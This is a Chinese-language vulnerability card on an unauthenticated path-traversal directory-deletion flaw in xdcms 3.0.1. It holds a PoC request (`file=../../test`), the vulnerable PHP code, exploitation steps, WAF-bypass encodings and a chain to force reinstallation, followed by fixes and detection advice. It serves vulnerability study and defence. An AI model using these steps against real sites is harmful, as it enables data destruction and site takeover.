---
id: web-php-xdcms-data-delete-path-traversal-unlink-dir
title: xdcms 3.0.1 data 模块 delete 任意目录删除：file 参数拼接 DATA_PATH/backup 后 ../ 遍历，opendir/unlink/rmdir 清空任意目录
type: scenario
domain: web
path: web/php
technique: xdcms-data-delete-path-traversal-unlink-dir
tags:
- arbitrary-file-delete
- path-traversal
- php
- cms
- unlink
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V935
  verified_at: '2026-11-17T23:59:57+08:00'
  notes: 已对照原文与截图06核对：GET /index.php?m=xdcms&c=data&f=delete&file=../../test 未带 Cookie 即执行，响应 string(42) "C:\phpstudy_pro\WWW\data\backup/../../test"；delete() 中 trim->DATA_PATH.backup/拼接->is_dir->opendir/readdir->strpos点->@unlink->@rmdir 与原文一致；与 yxcms/cmseasy 等删除卡为 related 非同链（未授权 data 模块 + 清空目录实现）。修正利用步骤中 ../uploadfile 层级笔误为 ../../uploadfile（DATA_PATH 位于 WWW\data\）。重装组合按原文标注为推断未完整复现。未实测复现。
url: /docs/web/php/web-php-xdcms-data-delete-path-traversal-unlink-dir/
draft: false
kb_aliases:
- xdcms 任意文件删除
- xdcms data delete 遍历
- xdcms unlink 遍历删除
- xdcms 删除 install 锁
- xdcms 重装前提
---

## 一句话结论

xdcms 3.0.1 的 `index.php?m=xdcms&c=data&f=delete` 把 GET `file` 参数 `trim` 后直接拼成 `DATA_PATH.'backup/'.$file`，既不校验也不走白名单；传入 `file=../../test` 即用 `../` 走到任意目录，`is_dir` 命中后经 `opendir`/`readdir` 遍历目录、对文件名含点（`.`）的项逐个 `@unlink`，最后 `@rmdir` 删除空目录，从而清空任意可写目录（如删除 `install` 相关文件与目录以恢复安装流程）。

## 原理

- **路径拼接无约束**：`$dir = DATA_PATH.'backup/'.$file`，`$file` 来自 `trim($_GET["file"])`，没有 `basename()`、没有 `realpath()` 前缀校验、没有白名单；`../` 序列让最终路径逃出 `data/backup/` 基准目录。
- **删除逻辑在目录维度**：先 `if (is_dir($dir))`，非目录不进入；`opendir($dir)` 打开目录后 `readdir` 逐个遍历，跳过 `.`/`..`，对 `strpos($file,".")` 为真（文件名含点）的项执行 `@unlink($dir."/".$file)`；遍历结束 `@rmdir($dir)` 删除已清空的目录。因此它不是直接删除单个文件，而是"清空一个目录并删除该目录"，目标必须是存在的目录。
- **可遍历范围**：Web 进程对目标目录有写权限即可；在原文 Windows/phpstudy 环境下 `DATA_PATH.'backup/../../test'` 解析到 `WWW\test`（请求/响应中可见完整拼接路径），删除该目录内文件。
- **与安装锁的关系**：xdcms 安装完成后写入 `install/install_lock.txt`，再次访问安装程序时 `file_exists($insLockfile)` 为真则 `exit` 拒绝重装，且登录后台会删整个 `install` 目录；若安装锁/安装目录因故仍在，攻击者可用本删除接口清空安装目录（含锁文件）后重新走安装流程，设置新数据库与管理员，是一类"任意删除 → 恢复重装"的组合路径。原文将此作为推断提及，未给出完整重装 getshell 的端到端复现。

## 触发条件

- xdcms 3.0.1（PHP + MySQL）。
- 接口 `GET /index.php?m=xdcms&c=data&f=delete&file=<路径>` 可未授权访问（代码无鉴权判断）。
- `file` 拼出的目标路径是存在的目录，且 Web 进程对其内文件有删除权限。
- 目标目录内文件名需含 `.`（`strpos($file,".")` 判断），常规文件名均满足。

## 利用步骤

1. 探测接口：访问 `/index.php?m=xdcms&c=data&f=delete&file=存在目录名`，返回 `showmsg(C('success'),'-1')` 的成功提示即接口可用（目录不存在也返回成功，需结合效果判断）。
2. 确认拼接结果：若页面/日志回显 `string(n) "DATA_PATH/backup/<file>"`，可确认基准路径；原文响应为 `C:\phpstudy_pro\WWW\data\backup/../../test`。
3. 构造遍历路径：`file=../../test` 清空 `WWW\test`；`file=../../install` 清空安装目录（若存在）；`file=../../uploadfile` 清空 `WWW\uploadfile`（`DATA_PATH` 为 `WWW\data\`，故需两级 `../` 回到 Web 根），其余按需调整层数。
4. 观察目标目录：目录内文件被逐个删除，目录被 `rmdir`；对受保护/不存在的目录无效果。
5. 组合利用：若安装目录/锁文件仍在，删除后重新访问 `/install/` 走安装流程，设置攻击者控制的数据库与管理员账号（原文仅提出该方向，未完整复现）。

## PoC

```http
GET /index.php?m=xdcms&c=data&f=delete&file=../../test HTTP/1.1
Host: 127.0.0.1
User-Agent: Mozilla/5.0
```

```php
// system/module/xdcms/data（对应 c=data）delete()
public function delete(){
    $file=trim($_GET["file"]);
    $dir=DATA_PATH.'backup/'.$file;
    if(is_dir($dir)){
        if (false != ($handle = opendir ( $dir ))) {
            while ( false !== ($file = readdir ( $handle )) ) {
                if ($file != "." && $file != ".."&&strpos($file,".")) {
                    @unlink($dir."/".$file);
                }
            }
            closedir ( $handle );
        }
        @rmdir($dir);
    }
    showmsg(C('success'),'-1');
}
```

原文实测（图 06）：请求 `file=../../test` 后响应中打印拼接路径 `C:\phpstudy_pro\WWW\data\backup/../../test`，目标目录内容被删除。

## 变体与关联

- **同类 CMS 案例**：`web-php-beescms-admin-ajax-del-pic-traversal-unlink`、`web-php-bluecms-user-face-pic3-lit-pic-arbitrary-file-delete`、`web-php-cmseasy-image-deleteimg-dir-traversal-file-delete`、`web-php-luckmall-admin-file-delete-filepaths-traversal-unlink`、`web-php-wuzhicms-attachment-del-url-arbitrary-file-delete`、`web-php-zentao-backup-editor-arbitrary-file-delete` 等均为"路径拼接 + unlink"模式，本卡差异是 xdcms 以"清空目录 + rmdir"实现删除。
- **变体方向**：`file=..%2f..%2f` 编码绕过 WAF；Windows 下 `..\\` 与正斜杠混用；多层 `../` 结合已知绝对路径片段。
- **组合**：删除安装锁/安装目录恢复重装；删除 `.htaccess` 等防护文件；删除备份文件制造数据丢失（破坏性）。

## 检测与防御

- **代码修复**：文件名一律 `basename()`；对目标目录用 `realpath()` 规范化后 `str_starts_with` 校验必须位于允许子目录；删除接口强制鉴权与 CSRF 校验；只允许白名单文件类型/固定文件名。
- **检测**：请求 `file` 参数出现 `../`、`..%2f`、多层目录回溯；同一会话对多个目录发起 delete 请求；Web 目录文件异常减少、`install` 目录消失后紧跟安装程序访问。
- **加固**：生产环境 Web 进程对代码/安装目录只读；安装完成后彻底移除 `install` 目录而非仅依赖文件锁；定期校验关键文件完整性。
